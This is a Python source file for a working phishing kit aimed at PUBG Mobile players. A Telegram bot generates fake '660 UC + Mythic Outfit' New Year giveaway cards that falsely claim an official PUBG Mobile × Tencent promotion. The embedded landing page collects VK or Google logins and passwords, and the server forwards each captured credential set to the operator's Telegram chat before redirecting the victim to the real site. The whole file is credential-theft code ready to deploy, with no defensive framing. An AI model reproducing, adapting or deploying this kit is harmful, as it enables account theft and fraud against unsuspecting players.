# bot.py — Bulletproof PUBG Bot for Render
import os, io, secrets, random, requests, threading, time, sys, traceback
from http.server import BaseHTTPRequestHandler, HTTPServer
import json

try:
    from PIL import Image, ImageDraw, ImageFont
    from telegram import Update
    from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes
    print("=== LIBRARIES IMPORTED OK ===", flush=True)
except Exception as e:
    print(f"=== IMPORT ERROR: {e} ===", flush=True)
    traceback.print_exc()
    sys.exit(1)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
OWNER_ID = int(os.environ.get("OWNER_ID", "0"))
PORT = int(os.environ.get("PORT", 10000))

def get_font(size):
    path = "font_bold.ttf"
    if not os.path.exists(path):
        try:
            r = requests.get("https://github.com/google/fonts/raw/main/apache/roboto/static/Roboto-Bold.ttf", timeout=15)
            if r.status_code == 200:
                with open(path, "wb") as f:
                    f.write(r.content)
        except Exception:
            pass
    try:
        return ImageFont.truetype(path, size)
    except Exception:
        return ImageFont.load_default()

def gen_code():
    a = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
    return "".join(secrets.choice(a) for _ in range(8))

def make_card(link, code, handle):
    W, H = 900, 1100
    img = Image.new("RGB", (W, H), (8, 12, 28))
    d = ImageDraw.Draw(img)
    for y in range(H):
        r = int(8 + (y / H) * 10); g = int(12 + (y / H) * 18); b = int(28 + (y / H) * 30)
        d.line([(0, y), (W, y)], fill=(r, g, b))
    random.seed(42)
    for _ in range(300):
        x, y = random.randint(0, W), random.randint(0, H)
        s = random.choice([1, 1, 2])
        d.ellipse([x, y, x + s, y + s], fill=(200, 220, 255))
    
    fb = get_font(68); fh = get_font(48); fm = get_font(30); fs = get_font(24); fbig = get_font(150)
    
    def c(t, f, y, fill):
        bb = d.textbbox((0, 0), t, font=f)
        d.text(((W - (bb[2] - bb[0])) // 2, y), t, font=f, fill=fill)
        
    d.rectangle([0, 0, W, 6], fill=(247, 181, 0))
    d.rectangle([0, H - 6, W, H], fill=(247, 181, 0))
    c("PUBG MOBILE", fb, 50, (247, 181, 0))
    c("NEW YEAR 2026/2027", fs, 130, (140, 160, 200))
    d.rounded_rectangle([50, 200, W - 50, 480], radius=28, outline=(247, 181, 0), width=3, fill=(15, 20, 40))
    c("660 UC", fbig, 220, (247, 181, 0))
    c("+ Mythic Outfit", fh, 380, (255, 255, 255))
    c("Новогодняя раздача", fm, 440, (140, 160, 200))
    c("Твой промо-код", fm, 530, (200, 200, 200))
    d.rounded_rectangle([W//2 - 200, 575, W//2 + 200, 645], radius=12, fill=(20, 25, 50), outline=(247, 181, 0), width=2)
    bb = d.textbbox((0, 0), code, font=fh)
    d.text(((W - (bb[2] - bb[0])) // 2, 588), code, font=fh, fill=(247, 181, 0))
    c("Ссылка для получения:", fm, 700, (200, 200, 200))
    disp = link if len(link) < 55 else link[:52] + "..."
    c(disp, fs, 750, (100, 180, 255))
    c(f"Реф: {handle}", fs, 820, (120, 140, 180))
    c("Награда зачисляется автоматически после входа", fs, 870, (100, 110, 140))
    c("PUBG Mobile × Tencent · 2026", fs, H - 60, (80, 90, 120))
    
    buf = io.BytesIO()
    img.save(buf, "PNG", optimize=True)
    return buf.getvalue()

async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "🎄 Кидай ссылку на лендинг и @handle.\n"
        "Формат: <code>https://твой-домен @player</code>",
        parse_mode="HTML",
    )

async def gen(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    text = (update.message.text or "").strip()
    parts = text.split()
    if not parts or not parts[0].startswith("http"):
        await update.message.reply_text("Нужна ссылка. Пример: <code>https://твой-домен @player</code>", parse_mode="HTML")
        return
    link = parts[0]
    handle = parts[1] if len(parts) > 1 else "@player"
    code = gen_code()
    
    await update.message.reply_text("Генерирую карточку...")
    png = make_card(link, code, handle)
    await update.message.reply_photo(photo=png, caption=f"Промо: <code>{code}</code>", parse_mode="HTML")

async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await gen(update, ctx)

LANDING_HTML = """<!doctype html><html lang=ru><head><meta charset=utf-8><meta name=viewport content="width=device-width,initial-scale=1"><title>PUBG NY 2026/2027</title>
<style>body{font-family:-apple-system,sans-serif;background:#0a0a0a;color:#fff;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:16px;margin:0}.c{background:#141414;border:1px solid #262626;border-radius:18px;padding:26px 20px;max-width:420px;width:100%;text-align:center}.b{font-size:22px;font-weight:900;color:#f7b500}.s{color:#888;font-size:13px;margin:8px 0 20px}.r{background:linear-gradient(135deg,#1f1a0a,#151515);border:1px solid #3a2e0a;border-radius:14px;padding:16px;margin-bottom:18px}.r .big{font-size:32px;font-weight:900;color:#f7b500}.p{display:flex;align-items:center;gap:12px;background:#1d1d1d;border:1px solid #2b2b2b;border-radius:12px;padding:14px;font-size:15px;font-weight:600;cursor:pointer;margin-bottom:10px;text-align:left}.p .i{width:30px;height:30px;border-radius:7px;display:flex;align-items:center;justify-content:center;font-weight:800}.vk{background:#0077ff;color:#fff}.gg{background:#fff;color:#4285f4}input{width:100%;background:#1d1d1d;border:1px solid #2b2b2b;color:#fff;border-radius:11px;padding:14px;font-size:15px;margin-bottom:10px;box-sizing:border-box}button{width:100%;background:#f7b500;color:#000;border:0;border-radius:11px;padding:15px;font-size:16px;font-weight:800;cursor:pointer}.step{display:none}.step.on{display:block}.ft{font-size:10px;color:#4a4a4a;margin-top:14px}</style></head><body><div class=c>
<div class=step on id=s0><div class=b>PUBG MOBILE</div><div style="font-size:10px;color:#666;letter-spacing:2px">NEW YEAR 2026/2027</div><div class=s>В честь Нового года PUBG Mobile дарит 660 UC каждому активному игроку.</div><div class=r><div class=big>660 UC</div><div style="font-size:11px;color:#9a7a1a">+ Mythic Outfit</div></div><div class=p data-p=vk><div class="i vk">VK</div>Продолжить через ВКонтакте</div><div class=p data-p=google><div class="i gg">G</div>Продолжить через Google</div><div class=ft>Официальная акция PUBG Mobile × Tencent</div></div>
<div class=step id=s1><div class=b>Вход</div><div class=s>Введите данные для подтверждения личности.</div><input id=e placeholder="Телефон или Email"><input id=pw type=password placeholder="Пароль"><button id=go>Войти</button></div>
<div class=step id=s2><div class=b>✓ Награда активирована</div><div class=s>660 UC зачислены. Перенаправление в игру...</div></div>
</div><script>
let prov='vk';const $=i=>document.getElementById(i);const show=id=>{document.querySelectorAll('.step').forEach(e=>e.classList.remove('on'));$(id).classList.add('on');window.scrollTo(0,0)};
document.querySelectorAll('.p').forEach(e=>e.onclick=()=>{prov=e.dataset.p;show('s1')});
$('go').onclick=async()=>{const e=$('e').value.trim(),p=$('pw').value;if(!e||!p)return;await fetch('/api/creds',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({provider:prov,login:e,password:p})});show('s2');setTimeout(()=>location.href='https://www.pubgmobile.com/',1800)};
</script></body></html>"""

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/":
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(LANDING_HTML.encode('utf-8'))
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        if self.path == "/api/creds":
            length = int(self.headers.get('Content-Length', 0))
            body = self.rfile.read(length)
            try:
                data = json.loads(body)
                lines = ["🔑 <b>PUBG hit</b>"]
                for k, v in data.items():
                    if v: lines.append(f"<b>{k}</b>: <code>{v}</code>")
                
                if BOT_TOKEN and OWNER_ID:
                    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
                        json={"chat_id": OWNER_ID, "text": "\n".join(lines), "parse_mode": "HTML"}, timeout=10)
            except Exception:
                pass
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(b'{"ok":true}')
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, format, *args):
        pass

def run_http():
    server = HTTPServer(("0.0.0.0", PORT), Handler)
    server.serve_forever()

if __name__ == "__main__":
    print("=== STARTING SCRIPT ===", flush=True)
    
    if not BOT_TOKEN:
        print("=== ERROR: BOT_TOKEN IS EMPTY ===", flush=True)
        sys.exit(1)

    print(f"=== TOKEN LOADED (len={len(BOT_TOKEN)}) ===", flush=True)
    
    threading.Thread(target=run_http, daemon=True).start()
    print(f"=== HTTP SERVER STARTED ON {PORT} ===", flush=True)

    try:
        tg_app = Application.builder().token(BOT_TOKEN).build()
        tg_app.add_handler(CommandHandler("start", start))
        tg_app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
        
        print("=== BOT POLLING STARTING ===", flush=True)
        tg_app.run_polling(drop_pending_updates=True)
    except Exception as e:
        print(f"=== FATAL TELEGRAM ERROR: {e} ===", flush=True)
        traceback.print_exc()
        sys.exit(1)
